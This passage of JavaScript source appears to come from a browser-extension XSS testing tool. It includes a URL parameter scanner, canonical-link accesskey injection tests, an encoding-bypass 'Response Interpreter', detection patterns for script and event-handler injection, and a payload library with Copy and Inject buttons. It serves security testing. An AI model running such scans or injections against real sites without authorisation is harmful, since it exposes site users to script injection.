            <p>Use <code>&amp;apos;</code> instead of <code>'</code> or <code>&amp;#39;</code></p>
          </div>
        ` : ''}
        
        <div class="reflection-row">
          <label>🎯 Suggested Payloads for This Context:</label>
          <div class="suggested-payloads">
            ${getSuggestedPayloads(r).map(p => `
              <div class="suggested-payload" onclick="copyPayload(this)" data-payload="${escapeAttr(p)}">
                <code>${escapeHtml(p)}</code>
                <button class="copy-btn">Copy</button>
              </div>
            `).join('')}
          </div>
        </div>
      </div>
    </div>
  `).join('');
}

function getSuggestedPayloads(context) {
  const payloads = [];
  
  context.suggestions.forEach(suggestion => {
    const config = CONTEXT_SUGGESTIONS[suggestion];
    if (config) {
      // Add specific payloads first (most relevant)
      if (config.specificPayloads) {
        payloads.push(...config.specificPayloads);
      }
      // Then add from categories
      config.payloadCategories.forEach(cat => {
        if (PAYLOADS[cat]) {
          payloads.push(...PAYLOADS[cat].payloads.slice(0, 5));
        }
      });
    }
  });
  
  // Remove duplicates and limit
  return [...new Set(payloads)].slice(0, 15);
}

function getContextDescription(r) {
  switch (r.type) {
    case 'javascript':
      if (r.encoding.backslashEscaped) {
        return `Inside &lt;script&gt; tag - ${r.subtype || 'code'} context with BACKSLASH ESCAPING`;
      }
      return `Inside &lt;script&gt; tag - ${r.subtype || 'code'} context`;
    case 'event_handler':
      if (r.encoding.backslashEscaped) {
        return `Inside ${r.subtype || 'on*'} event handler - QUOTES ESCAPED WITH BACKSLASH - Use HTML entities!`;
      }
      return `Inside ${r.subtype || 'on*'} event handler`;
    case 'attribute':
      return `Inside &lt;${r.tag || 'tag'}&gt; ${r.subtype || 'attribute'} attribute`;
    case 'angular':
      return 'AngularJS template expression context {{ }}';
    case 'html':
    default:
      if (r.encoding.anglesEncoded) {
        return 'HTML body context - angle brackets are HTML-encoded';
      }
      return 'HTML body context - tags may be injectable';
  }
}

function computeDiff(before, after) {
  const beforeLines = before.split('\n');
  const afterLines = after.split('\n');
  
  const beforeSet = new Set(beforeLines.map(l => l.trim()).filter(Boolean));
  const afterSet = new Set(afterLines.map(l => l.trim()).filter(Boolean));
  
  const added = [];
  const removed = [];
  
  afterLines.forEach((line, idx) => {
    const trimmed = line.trim();
    if (trimmed && !beforeSet.has(trimmed)) {
      added.push({ line: trimmed, lineNum: idx + 1 });
    }
  });
  
  beforeLines.forEach((line, idx) => {
    const trimmed = line.trim();
    if (trimmed && !afterSet.has(trimmed)) {
      removed.push({ line: trimmed, lineNum: idx + 1 });
    }
  });
  
  return { added, removed };
}

function displayDiff(diff) {
  const container = document.getElementById('snapshotDiff');
  
  if (diff.added.length === 0 && diff.removed.length === 0) {
    container.innerHTML = '<div class="empty-state"><div class="empty-icon">🔄</div><h3>No Differences</h3><p>The pages are identical - make sure you submitted the form!</p></div>';
    return;
  }
  
  container.innerHTML = `
    <div class="diff-stats">
      <span class="diff-stat added">+${diff.added.length} lines added</span>
      <span class="diff-stat removed">-${diff.removed.length} lines removed</span>
    </div>
    <div class="diff-lines">
      ${diff.added.slice(0, 100).map(d => `<div class="diff-line added"><span class="line-num">${d.lineNum}</span><span class="line-prefix">+</span><span class="line-content">${highlightMarker(escapeHtml(d.line), state.testMarker)}</span></div>`).join('')}
      ${diff.removed.slice(0, 50).map(d => `<div class="diff-line removed"><span class="line-num">${d.lineNum}</span><span class="line-prefix">-</span><span class="line-content">${escapeHtml(d.line)}</span></div>`).join('')}
    </div>
  `;
  
  log('info', `Diff: +${diff.added.length} added, -${diff.removed.length} removed`);
}

function resetSnapshots() {
  state.beforeSnapshot = null;
  state.afterSnapshot = null;
  
  // Generate new marker
  state.testMarker = 'VULNTEST' + Math.random().toString(36).substring(2, 8).toUpperCase();
  document.getElementById('testMarker').value = state.testMarker;
  
  updateStatus('beforeStatus', false, 'Not taken');
  updateStatus('afterStatus', false, 'Not taken');
  document.getElementById('takeAfterBtn').disabled = true;
  document.getElementById('analyzeBtn').disabled = true;
  document.getElementById('beforeRaw').textContent = 'No snapshot taken';
  document.getElementById('afterRaw').textContent = 'No snapshot taken';
  document.getElementById('snapshotAnalysis').innerHTML = '<div class="empty-state"><div class="empty-icon">📸</div><h3>No Analysis Yet</h3><p>Follow the snapshot workflow to analyze reflection contexts</p></div>';
  document.getElementById('snapshotDiff').innerHTML = '<div class="empty-state"><div class="empty-icon">📊</div><h3>No Diff Available</h3></div>';
  
  log('info', 'Snapshots reset');
  log('info', `New test marker: ${state.testMarker}`);
}

async function autoFillForms() {
  if (!state.targetTabId) {
    log('error', 'No target tab');
    return;
  }
  
  try {
    const response = await chrome.tabs.sendMessage(state.targetTabId, {
      action: 'AUTO_FILL',
      marker: state.testMarker
    });
    
    if (response && response.filled) {
      log('success', `✓ Auto-filled ${response.filled} field(s)`);
      if (response.fields) {
        response.fields.forEach(f => {
          log('info', `  → ${f.type}: ${f.name}`);
        });
      }
      log('warning', 'Now submit the form manually, then take AFTER snapshot');
    }
  } catch (e) {
    log('error', `Auto-fill failed: ${e.message}`);
  }
}

// ============ URL SCANNER ============
function updateSelectedPayloadCount() {
  const selectedCategories = document.querySelectorAll('#urlPayloadSelector .cat-btn.selected');
  let totalPayloads = 0;
  
  selectedCategories.forEach(btn => {
    const cat = btn.dataset.cat;
    if (PAYLOADS[cat]) {
      totalPayloads += PAYLOADS[cat].payloads.length;
    }
  });
  
  document.getElementById('selectedPayloadCount').textContent = totalPayloads;
}

function getSelectedPayloads() {
  const selectedCategories = document.querySelectorAll('#urlPayloadSelector .cat-btn.selected');
  const payloads = [];
  
  selectedCategories.forEach(btn => {
    const cat = btn.dataset.cat;
    if (PAYLOADS[cat]) {
      PAYLOADS[cat].payloads.forEach(p => {
        payloads.push({ payload: p, category: cat });
      });
    }
  });
  
  return payloads;
}

function parseUrlParams(url) {
  const container = document.getElementById('detectedParams');
  
  try {
    const urlObj = new URL(url);
    const params = [...urlObj.searchParams.entries()];
    const hash = urlObj.hash;
    
    if (params.length === 0 && !hash) {
      container.innerHTML = '<div class="empty-small">No URL parameters or hash detected</div>';
      return;
    }
    
    let html = '';
    params.forEach(([key, value]) => {
      html += `
        <div class="param-item">
          <span class="param-key">${escapeHtml(key)}</span>
          <span class="param-value">${escapeHtml(value.substring(0, 30))}${value.length > 30 ? '...' : ''}</span>
        </div>`;
    });
    
    if (hash) {
      html += `
        <div class="param-item">
          <span class="param-key">#hash</span>
          <span class="param-value">${escapeHtml(hash.substring(0, 30))}</span>
        </div>`;
    }
    
    container.innerHTML = html;
  } catch (e) {
    container.innerHTML = '<div class="empty-small">Invalid URL</div>';
  }
}

async function startUrlScan() {
  const url = document.getElementById('scanUrl').value;
  const marker = document.getElementById('urlTestMarker').value || 'URLTEST123';
  
  if (!url) {
    log('error', 'Enter a URL to scan');
    return;
  }
  
  const selectedPayloads = getSelectedPayloads();
  if (selectedPayloads.length === 0) {
    log('error', 'Select at least one payload category to test');
    return;
  }
  
  log('info', '═══════════════════════════════════════════');
  log('info', '       URL PARAMETER SCAN');
  log('info', '═══════════════════════════════════════════');
  log('info', `Testing ${selectedPayloads.length} payloads`);
  
  const progress = document.getElementById('urlScanProgress');
  const progressFill = document.getElementById('urlProgressFill');
  const progressText = document.getElementById('urlProgressText');
  progress.style.display = 'block';
  
  const results = [];
  
  try {
    const urlObj = new URL(url);
    const baseUrl = urlObj.origin + urlObj.pathname;
    const params = [...urlObj.searchParams.entries()];
    const scanHash = document.getElementById('scanHash').checked;
    const scanCanonical = document.getElementById('scanCanonical').checked;
    const testDirectUrl = document.getElementById('testDirectUrl')?.checked ?? true;
    
    // ========================================
    // PHASE 1: Check for Canonical Link Tag
    // ========================================
    log('info', '--- Phase 1: Checking page structure ---');
    progressText.textContent = 'Analyzing page structure...';
    
    let hasCanonical = false;
    let canonicalReflectsUrl = false;
    let baseHtml = '';
    
    try {
      const response = await fetch(url, { credentials: 'include' });
      baseHtml = await response.text();
      
      // Check for canonical link tag
      const canonicalMatch = baseHtml.match(/<link[^>]*rel=["']?canonical["']?[^>]*href=["']?([^"'\s>]+)["']?[^>]*>/i);
      if (canonicalMatch) {
        hasCanonical = true;
        const canonicalHref = canonicalMatch[1];
        log('info', `  Found canonical link: ${canonicalHref.substring(0, 80)}...`);
        
        // Check if URL path/params are in canonical
        if (canonicalHref.includes(urlObj.pathname) || canonicalHref.includes(urlObj.search)) {
          canonicalReflectsUrl = true;
          log('warning', '  ⚠ URL appears to reflect in canonical link tag!');
          log('warning', '  → This is a potential XSS vector via accesskey injection');
        }
      }
    } catch (e) {
      log('warning', `Could not fetch base page: ${e.message}`);
    }
    
    // ========================================
    // PHASE 2: Test Canonical Link XSS & Direct URL Injection
    // ========================================
    if ((scanCanonical && (hasCanonical || canonicalReflectsUrl)) || testDirectUrl) {
      log('info', '');
      log('info', '--- Phase 2: Testing Canonical Link XSS & Direct URL Injection ---');
      
      const canonicalPayloads = selectedPayloads.filter(p => p.category === 'canonical');
      
      if (canonicalPayloads.length > 0) {
        let testedUrls = new Set();
        
        for (const { payload, category } of canonicalPayloads) {
          progressText.textContent = `Testing canonical: ${payload.substring(0, 30)}...`;
          
          // Generate multiple URL variants to test
          const urlVariants = [];
          
          // Variant 1: Append to base URL with ?
          if (!payload.startsWith('?') && !payload.startsWith('&') && !payload.startsWith('/')) {
            urlVariants.push(baseUrl + '?' + payload);
          }
          
          // Variant 2: Payload as-is appended
          if (payload.startsWith('?')) {
            urlVariants.push(baseUrl + payload);
          } else if (payload.startsWith('/')) {
            urlVariants.push(urlObj.origin + payload);
          } else if (payload.startsWith('&')) {
            urlVariants.push(baseUrl + '?' + payload.substring(1));
          }
          
          // Variant 3: Append to current URL
          if (url.includes('?')) {
            urlVariants.push(url + (payload.startsWith('&') ? '' : '&') + payload.replace(/^\?/, ''));
          } else {
            urlVariants.push(url + (payload.startsWith('?') ? '' : '?') + payload.replace(/^[?&]/, ''));
          }
          
          // Variant 4: URL encode the payload
          const encodedPayload = payload.replace(/'/g, '%27').replace(/=/g, '%3D');
          urlVariants.push(baseUrl + encodedPayload);
          
          // Test each variant
          for (const testUrl of urlVariants) {
            if (testedUrls.has(testUrl)) continue;
            testedUrls.add(testUrl);
            
            try {
              const response = await fetch(testUrl, { credentials: 'include' });
              const html = await response.text();
              
              // Check if payload is in canonical link
              const canonicalMatch = html.match(/<link[^>]*rel=["']?canonical["']?[^>]*>/i);
              if (canonicalMatch) {
                const canonicalTag = canonicalMatch[0];
                
                // Check for accesskey/onclick injection
                const hasAccesskey = /accesskey\s*=/i.test(canonicalTag);
                const hasOnclick = /onclick\s*=/i.test(canonicalTag);
                const hasOtherEvent = /\son\w+\s*=/i.test(canonicalTag);
                const hasTabindex = /tabindex\s*=/i.test(canonicalTag);
                
                if (hasAccesskey || hasOnclick || hasOtherEvent) {
                  log('success', `  ✓ CANONICAL XSS FOUND!`);
                  log('success', `    Payload: ${payload}`);
                  log('success', `    URL: ${testUrl.substring(0, 80)}...`);
                  log('info', `    Tag: ${canonicalTag.substring(0, 120)}...`);
                  
                  // Determine the access key from payload
                  const accessKeyMatch = payload.match(/accesskey=['"]?([a-z])['"]?/i);
                  const accessKey = accessKeyMatch ? accessKeyMatch[1].toUpperCase() : 'X';
                  
                  results.push({
                    paramName: 'URL Path/Query',
                    paramType: 'canonical',
                    payload,
                    category,
                    testUrl,
                    reflected: true,
                    vulnType: 'Canonical Link XSS (Accesskey)',
                    isCanonical: true,
                    canonicalTag,
                    accessKey,
                    triggerInfo: {
                      windows: `ALT+SHIFT+${accessKey}`,
                      macos: `CTRL+ALT+${accessKey}`,
                      linux: `ALT+${accessKey}`
                    }
                  });
                  
                  addFinding({
                    type: 'canonical_xss',
                    xssType: 'Canonical Link XSS',
                    payload,
                    url: testUrl,
                    severity: 'high',
                    timestamp: Date.now(),
                    note: `Requires user interaction: Press accesskey "${accessKey}"`
                  });
                  
                  // Found one, skip other variants of this payload
                  break;
                } else if (hasTabindex) {
                  log('info', `  Tabindex injected (may work with autofocus): ${testUrl.substring(0, 60)}...`);
                }
              }
              
              // Also check for direct reflection anywhere in the page
              if (html.includes(payload)) {
                const context = analyzeReflectionContext(html, html.indexOf(payload), payload);
                if (context.type === 'attribute' || context.type === 'event_handler') {
                  log('info', `  Payload also reflects in ${context.type} context`);
                }
              }
            } catch (e) {}
            
            await delay(30);
          }
        }
      } else {
        log('warning', '  No canonical payloads selected. Select "Canonical" category to test.');
        log('info', '  Canonical XSS payloads inject accesskey/onclick into <link rel="canonical"> tag');
      }
    }
    
    // ========================================
    // PHASE 3: Find Reflective Parameters
    // ========================================
    log('info', '');
    log('info', '--- Phase 3: Finding reflective parameters ---');
    const reflectiveParams = [];
    
    for (const [key, value] of params) {
      progressText.textContent = `Checking if ${key} reflects...`;
      const testUrl = new URL(url);
      testUrl.searchParams.set(key, marker);
      
      try {
        const response = await fetch(testUrl.href, { credentials: 'include' });
        const html = await response.text();
        
        if (html.includes(marker)) {
          log('success', `  ✓ Parameter "${key}" reflects in response!`);
          const context = analyzeReflectionContext(html, html.indexOf(marker), marker);
          reflectiveParams.push({ key, context, html });
          
          // Check if reflected in canonical
          if (scanCanonical) {
            const canonicalMatch = html.match(/<link[^>]*rel=["']?canonical["']?[^>]*>/i);
            if (canonicalMatch && canonicalMatch[0].includes(marker)) {
              log('warning', `  ⚠ Also reflected in CANONICAL LINK tag!`);
              context.isCanonical = true;
              context.suggestions.push('canonical');
            }
          }
        } else {
          log('info', `  ✗ Parameter "${key}" does not reflect`);
        }
      } catch (e) {
        log('warning', `  Could not test ${key}: ${e.message}`);
      }
      
      await delay(50);
    }
    
    // Also test if the URL path itself reflects (for canonical)
    if (scanCanonical && canonicalReflectsUrl) {
      log('info', '  Testing URL path reflection for canonical...');
      reflectiveParams.push({ 
        key: 'URL_PATH', 
        context: { type: 'canonical', isCanonical: true }, 
        isPath: true 
      });
    }
    
    // Test hash if enabled
    if (scanHash) {
      progressText.textContent = 'Checking hash fragment...';
      // Note: Hash is client-side only, can't test via fetch
      log('info', '  Hash fragments are client-side only - test manually with DOM XSS payloads');
    }
    
    // ========================================
    // PHASE 4: Test Payloads on Reflective Params
    // ========================================
    if (reflectiveParams.length > 0) {
      log('info', '');
      log('info', '--- Phase 4: Testing payloads on reflective parameters ---');
      
      const nonCanonicalPayloads = selectedPayloads.filter(p => p.category !== 'canonical');
      let totalTests = reflectiveParams.filter(p => !p.isPath).length * nonCanonicalPayloads.length;
      let completed = 0;
      
      for (const param of reflectiveParams) {
        if (param.isPath) continue; // Skip path-based (already tested with canonical)
        
        log('info', `Testing payloads on parameter: ${param.key}`);
        
        for (const { payload, category } of nonCanonicalPayloads) {
          completed++;
          progressFill.style.width = `${(completed / totalTests) * 100}%`;
          progressText.textContent = `Testing ${param.key}: ${payload.substring(0, 30)}...`;
          
          try {
            const testUrl = new URL(url);
            testUrl.searchParams.set(param.key, payload);
            
            const response = await fetch(testUrl.href, { credentials: 'include' });
            const html = await response.text();
            
            // Check if payload is reflected without encoding
            const payloadReflected = html.includes(payload);
            
            // Check for specific dangerous patterns
            const dangerousPatterns = [
              { pattern: /<script[^>]*>[^<]*alert\s*\(/i, name: 'Script execution' },
              { pattern: /on\w+\s*=\s*["']?[^"']*alert\s*\(/i, name: 'Event handler' },
              { pattern: /javascript\s*:/i, name: 'JavaScript protocol' },
              { pattern: /<img[^>]*onerror\s*=/i, name: 'IMG onerror' },
              { pattern: /<svg[^>]*onload\s*=/i, name: 'SVG onload' },
              { pattern: /accesskey\s*=.*onclick\s*=/i, name: 'Accesskey XSS' },
              { pattern: /<iframe[^>]*src\s*=\s*["']?javascript:/i, name: 'Iframe javascript:' }
            ];
            
            let vulnType = null;
            for (const { pattern, name } of dangerousPatterns) {
              if (pattern.test(html)) {
                vulnType = name;
                break;
              }
            }
            
            if (payloadReflected || vulnType) {
              log('success', `  ✓ ${vulnType ? 'VULNERABLE' : 'REFLECTED'}: ${payload.substring(0, 50)}`);
              
              const result = {
                paramName: param.key,
                paramType: param.isHash ? 'hash' : 'parameter',
                payload,
                category,
                testUrl: testUrl.href,
                reflected: payloadReflected,
                vulnType,
                context: payloadReflected ? analyzeReflectionContext(html, html.indexOf(payload), payload) : null,
                isCanonical: param.context?.isCanonical
              };
              
              results.push(result);
              
              addFinding({
                type: 'url_xss',
                xssType: vulnType || 'Reflected XSS',
                paramName: param.key,
                payload,
                url: testUrl.href,
                context: result.context,
                severity: vulnType ? 'critical' : 'high',
                timestamp: Date.now()
              });
            }
          } catch (e) {}
          
          // Small delay to avoid rate limiting
          if (completed % 10 === 0) {
            await delay(100);
          }
        }
      }
    }
    
    displayUrlResults(results);
    
    if (results.length > 0) {
      log('success', `✓ URL scan complete: ${results.length} vulnerability/ies found!`);
    } else {
      log('info', 'URL scan complete: No unencoded payload reflections found.');
      if (hasCanonical) {
        log('info', 'Try selecting "Canonical" category and testing manually.');
      }
    }
    
  } catch (e) {
    log('error', `URL scan failed: ${e.message}`);
  } finally {
    progress.style.display = 'none';
    progressFill.style.width = '0%';
  }
}

async function testUrlReflection(testUrl, marker, paramName, paramType) {
  try {
    const response = await fetch(testUrl, {
      credentials: 'include',
      headers: { 'Accept': 'text/html' }
    });
    const html = await response.text();
    
    if (html.includes(marker)) {
      const context = analyzeReflectionContext(html, html.indexOf(marker), marker);
      
      log('success', `  ✓ Reflected in ${paramType} "${paramName}" - ${context.type} context`);
      
      // Add to findings
      addFinding({
        type: 'url_reflection',
        xssType: 'Reflected XSS',
        paramName,
        paramType,
        url: testUrl,
        context,
        marker,
        severity: calculateSeverity(context),
        timestamp: Date.now()
      });
      
      return {
        paramName,
        paramType,
        testUrl,
        context,
        reflected: true
      };
    }
    
    log('info', `  ✗ No reflection in ${paramType} "${paramName}"`);
    return null;
    
  } catch (e) {
    log('warning', `  Could not test ${paramName}: ${e.message}`);
    return null;
  }
}

function displayUrlResults(results) {
  const container = document.getElementById('urlScanResults');
  
  if (results.length === 0) {
    container.innerHTML = `
      <div class="empty-state">
        <div class="empty-icon">🔍</div>
        <h3>No Vulnerabilities Found</h3>
        <p>No unencoded payload reflections detected in URL parameters.</p>
        <p style="margin-top:10px;font-size:12px;color:var(--text-dim);">
          Tips:
        </p>
        <ul style="text-align:left;font-size:12px;color:var(--text-dim);margin-top:8px;padding-left:20px;">
          <li>Select "Canonical" category for canonical link XSS</li>
          <li>Try the Snapshot Analyzer for stored XSS</li>
          <li>Check the Response Interpreter for encoding analysis</li>
        </ul>
      </div>`;
    return;
  }
  
  container.innerHTML = results.map(r => `
    <div class="url-result-card ${r.vulnType ? 'vuln-confirmed' : ''} ${r.isCanonical ? 'canonical-vuln' : ''}">
      <div class="result-header">
        <span class="severity-badge ${r.vulnType ? 'critical' : 'high'}">${r.vulnType ? 'VULNERABLE' : 'REFLECTED'}</span>
        <span class="param-badge ${r.paramType}">${r.paramType}</span>
        <span class="param-name">${escapeHtml(r.paramName)}</span>
        ${r.isCanonical ? '<span class="reflection-type type-canonical">CANONICAL</span>' : ''}
        ${r.vulnType ? `<span class="vuln-type">${escapeHtml(r.vulnType)}</span>` : ''}
      </div>
      
      <div class="result-body">
        <div class="result-row">
          <label>Category:</label>
          <span class="payload-category-tag">${escapeHtml(r.category)}</span>
        </div>
        
        <div class="result-row">
          <label>Payload:</label>
          <div class="payload-display">
            <code>${escapeHtml(r.payload)}</code>
            <button class="copy-btn" onclick="copyPayload(this); event.stopPropagation();" data-payload="${escapeAttr(r.payload)}">Copy</button>
          </div>
        </div>
        
        <div class="result-row">
          <label>Test URL:</label>
          <div class="url-display">
            <a href="${escapeAttr(r.testUrl)}" target="_blank" class="test-url">${escapeHtml(r.testUrl)}</a>
            <button class="copy-btn" onclick="navigator.clipboard.writeText('${escapeAttr(r.testUrl)}'); this.textContent='✓'; setTimeout(()=>this.textContent='Copy URL',1000); event.stopPropagation();">Copy URL</button>
          </div>
        </div>
        
        ${r.canonicalTag ? `
        <div class="result-row">
          <label>Injected Canonical Tag:</label>
          <pre class="code-snippet">${escapeHtml(r.canonicalTag)}</pre>
        </div>
        ` : ''}
        
        ${r.context?.snippet ? `
        <div class="result-row">
          <label>Context:</label>
          <pre class="code-snippet">${highlightMarker(escapeHtml(r.context.snippet), r.payload)}</pre>
        </div>
        ` : ''}
        
        ${r.isCanonical || r.triggerInfo ? `
        <div class="result-row trigger-info">
          <label>🎯 How to Trigger the XSS:</label>
          <div class="trigger-instructions">
            <p><strong>This XSS requires user interaction via accesskey.</strong></p>
            <div class="trigger-steps">
              <div class="trigger-step">
                <span class="step-num">1</span>
                <span>Copy the test URL and open it in a new browser tab</span>
              </div>
              <div class="trigger-step">
                <span class="step-num">2</span>
                <span>Press the following key combination:</span>
              </div>
            </div>
            <div class="key-combos">
              <div class="key-combo">
                <span class="os">Windows:</span>
                <kbd>ALT</kbd> + <kbd>SHIFT</kbd> + <kbd>${r.accessKey || 'X'}</kbd>
              </div>
              <div class="key-combo">
                <span class="os">MacOS:</span>
                <kbd>CTRL</kbd> + <kbd>ALT</kbd> + <kbd>${r.accessKey || 'X'}</kbd>
              </div>
              <div class="key-combo">
                <span class="os">Linux:</span>
                <kbd>ALT</kbd> + <kbd>${r.accessKey || 'X'}</kbd>
              </div>
            </div>
            <p class="trigger-note">💡 The access key is "<strong>${r.accessKey || 'x'}</strong>" from the payload <code>accesskey='${(r.accessKey || 'x').toLowerCase()}'</code></p>
            <div class="verify-steps">
              <p><strong>Alternative verification:</strong></p>
              <ol>
                <li>Open the test URL</li>
                <li>Right-click on the page → View Page Source</li>
                <li>Search for <code>&lt;link rel="canonical"</code></li>
                <li>Verify it contains <code>onclick</code> and <code>accesskey</code></li>
              </ol>
            </div>
          </div>
        </div>
        ` : ''}
        
        ${!r.isCanonical && r.vulnType ? `
        <div class="result-row important-note">
          <label>⚠️ ${escapeHtml(r.vulnType)}</label>
          <p>This payload successfully injects executable code.</p>
          <p>Click the test URL to verify the vulnerability.</p>
        </div>
        ` : ''}
      </div>
    </div>
  `).join('');
}

function clearUrlResults() {
  document.getElementById('urlScanResults').innerHTML = `
    <div class="empty-state">
      <div class="empty-icon">🔗</div>
      <h3>No Scan Results</h3>
      <p>Enter a URL with parameters and click "Start URL Scan"</p>
    </div>`;
}

// ============ RESPONSE INTERPRETER ============
function interpretResponse() {
  const input = document.getElementById('interpreterInput').value.trim();
  const response = document.getElementById('interpreterResponse').value.trim();
  
  if (!input || !response) {
    log('error', 'Enter both your input and the response');
    return;
  }
  
  log('info', '═══════════════════════════════════════════');
  log('info', '       RESPONSE INTERPRETATION');
  log('info', '═══════════════════════════════════════════');
  
  const results = {
    inputFound: false,
    exactMatch: false,
    transformations: [],
    encodings: [],
    context: null,
    suggestions: []
  };
  
  // Check for exact match
  if (response.includes(input)) {
    results.inputFound = true;
    results.exactMatch = true;
    log('success', '✓ Input found EXACTLY as sent (no transformation)');
    
    const pos = response.indexOf(input);
    results.context = analyzeReflectionContext(response, pos, input);
  }
  
  // Check for common transformations
  const transformChecks = [
    { name: 'HTML Entity (<)', from: '<', to: '&lt;', desc: 'Angle brackets encoded' },
    { name: 'HTML Entity (>)', from: '>', to: '&gt;', desc: 'Angle brackets encoded' },
    { name: 'HTML Entity (")', from: '"', to: '&quot;', desc: 'Double quotes encoded' },
    { name: "HTML Entity (')", from: "'", to: '&#39;', desc: 'Single quotes encoded' },
    { name: "HTML Entity (&apos;)", from: "'", to: '&apos;', desc: 'Single quotes encoded' },
    { name: 'Backslash Escape (\')', from: "'", to: "\\'", desc: 'Single quotes escaped' },
    { name: 'Backslash Escape (")', from: '"', to: '\\"', desc: 'Double quotes escaped' },
    { name: 'Backslash Escape (\\)', from: '\\', to: '\\\\', desc: 'Backslashes escaped' },
    { name: 'URL Encode', from: '<', to: '%3C', desc: 'URL encoded' },
    { name: 'URL Encode', from: '>', to: '%3E', desc: 'URL encoded' },
    { name: 'Double URL Encode', from: '<', to: '%253C', desc: 'Double URL encoded' },
  ];
  
  transformChecks.forEach(check => {
    if (input.includes(check.from)) {
      const transformed = input.split(check.from).join(check.to);
      if (response.includes(transformed) || response.includes(check.to)) {
        results.transformations.push({
          name: check.name,
          original: check.from,
          transformed: check.to,
          description: check.desc
        });
        log('warning', `  Transform detected: ${check.from} → ${check.to} (${check.desc})`);
        
        if (!results.inputFound) {
          results.inputFound = true;
          const pos = response.indexOf(transformed) !== -1 ? response.indexOf(transformed) : response.indexOf(check.to);
          if (pos !== -1) {
            results.context = analyzeReflectionContext(response, pos, transformed);
          }
        }
      }
    }
  });
  
  // Check for case transformation
  if (!results.exactMatch) {
    if (response.toLowerCase().includes(input.toLowerCase())) {
      results.transformations.push({
        name: 'Case Change',
        description: 'Input case was modified'
      });
      log('info', '  Case transformation detected');
    }
  }
  
  // Determine bypass strategies
  if (results.transformations.some(t => t.name.includes('Backslash'))) {
    results.suggestions.push({
      strategy: 'HTML Entity Bypass',
      description: 'Use &apos; instead of \' or &#39;',
      payloads: PAYLOADS.event.payloads.filter(p => p.includes('&apos;') || p.includes('&#39;'))
    });
  }
  
  if (results.transformations.some(t => t.name.includes('HTML Entity'))) {
    results.suggestions.push({
      strategy: 'Try different context',
      description: 'HTML encoding is applied - look for JavaScript or event handler context',
      payloads: PAYLOADS.js.payloads.slice(0, 5)
    });
  }
  
  displayInterpretation(input, results);
}

function displayInterpretation(input, results) {
  const container = document.getElementById('interpretationResults');
  
  container.innerHTML = `
    <div class="interpretation-card">
      <h3>📊 Interpretation Results</h3>
      
      <div class="interp-section">
        <h4>Input Detection</h4>
        ${results.exactMatch 
          ? '<span class="status-found">✓ Input found EXACTLY as sent - no encoding applied!</span>'
          : results.inputFound 
            ? '<span class="status-transformed">⚠ Input found but TRANSFORMED (see below)</span>'
            : '<span class="status-not-found">✗ Input not found in response</span>'}
      </div>
      
      ${results.transformations.length > 0 ? `
        <div class="interp-section">
          <h4>Detected Transformations</h4>
          <table class="transform-table">
            <tr><th>Type</th><th>Original</th><th>Transformed To</th><th>Meaning</th></tr>
            ${results.transformations.map(t => `
              <tr>
                <td>${t.name}</td>
                <td><code>${escapeHtml(t.original || 'N/A')}</code></td>
                <td><code>${escapeHtml(t.transformed || 'N/A')}</code></td>
                <td>${t.description}</td>
              </tr>
            `).join('')}
          </table>
        </div>
      ` : ''}
      
      ${results.context ? `
        <div class="interp-section">
          <h4>Reflection Context</h4>
          <div class="context-info">
            <span class="reflection-type type-${results.context.type}">${results.context.type.toUpperCase()}</span>
            <span>${getContextDescription(results.context)}</span>
          </div>
          ${results.context.snippet ? `
            <pre class="code-snippet">${highlightMarker(escapeHtml(results.context.snippet), input)}</pre>
          ` : ''}
        </div>
      ` : ''}
      
      ${results.suggestions.length > 0 ? `
        <div class="interp-section">
          <h4>🎯 Bypass Strategies</h4>
          ${results.suggestions.map(s => `
            <div class="bypass-strategy">
              <h5>${s.strategy}</h5>
              <p>${s.description}</p>
              <div class="suggested-payloads">
                ${s.payloads.slice(0, 5).map(p => `
                  <div class="suggested-payload" onclick="copyPayload(this)" data-payload="${escapeAttr(p)}">
                    <code>${escapeHtml(p)}</code>
                    <button class="copy-btn">Copy</button>
                  </div>
                `).join('')}
              </div>
            </div>
          `).join('')}
        </div>
      ` : ''}
      
      ${results.context ? `
        <div class="interp-section">
          <h4>Suggested Payloads for Context</h4>
          <div class="suggested-payloads">
            ${getSuggestedPayloads(results.context).slice(0, 10).map(p => `
              <div class="suggested-payload" onclick="copyPayload(this)" data-payload="${escapeAttr(p)}">
                <code>${escapeHtml(p)}</code>
                <button class="copy-btn">Copy</button>
              </div>
            `).join('')}
          </div>
        </div>
      ` : ''}
    </div>
  `;
}

// ============ PAYLOAD LIBRARY ============
function renderPayloads(category) {
  const container = document.getElementById('payloadList');
  const searchTerm = document.getElementById('payloadSearch')?.value?.toLowerCase() || '';
  
  let payloadsToShow = [];
  
  if (category === 'all') {
    Object.entries(PAYLOADS).forEach(([cat, data]) => {
      data.payloads.forEach(p => {
        payloadsToShow.push({ payload: p, category: cat });
      });
    });
  } else if (category === 'custom') {
    state.customPayloads.forEach(p => {
      payloadsToShow.push({ payload: p, category: 'custom' });
    });
  } else if (PAYLOADS[category]) {
    PAYLOADS[category].payloads.forEach(p => {
      payloadsToShow.push({ payload: p, category });
    });
  }
  
  // Filter by search
  if (searchTerm) {
    payloadsToShow = payloadsToShow.filter(p => p.payload.toLowerCase().includes(searchTerm));
  }
  
  if (payloadsToShow.length === 0) {
    container.innerHTML = '<div class="empty-state"><div class="empty-icon">📦</div><h3>No Payloads</h3></div>';
    return;
  }
  
  container.innerHTML = payloadsToShow.map((p, idx) => `
    <div class="payload-card" onclick="selectPayloadCard(this)" data-payload="${escapeAttr(p.payload)}">
      <div class="payload-category-tag">${p.category}</div>
      <code class="payload-code">${escapeHtml(p.payload)}</code>
      <div class="payload-actions">
        <button class="btn-icon-sm" onclick="copyPayload(this); event.stopPropagation();" data-payload="${escapeAttr(p.payload)}">Copy</button>
        <button class="btn-icon-sm" onclick="testPayload('${escapeAttr(p.payload).replace(/'/g, "\\'")}'); event.stopPropagation();">Inject</button>
      </div>
    </div>
  `).join('');
}

function searchPayloads(term) {
  const activeCategory = document.querySelector('.category-btn.active')?.dataset.category || 'all';
  renderPayloads(activeCategory);
}

function addCustomPayloads() {
  const input = document.getElementById('customPayloadInput');
  const text = input.value.trim();
  
  if (!text) {
    log('warning', 'Enter at least one payload');
    return;
  }
  
  // Split by newlines and filter empty lines
  const payloads = text.split('\n')
    .map(line => line.trim())
    .filter(line => line.length > 0);
  
  if (payloads.length === 0) {
    log('warning', 'No valid payloads found');
    return;
  }
  
  // Check for duplicates
  let added = 0;
  let skipped = 0;
  
  payloads.forEach(payload => {
    // Check if already exists
    if (state.customPayloads.includes(payload) || PAYLOADS.custom.payloads.includes(payload)) {
      skipped++;
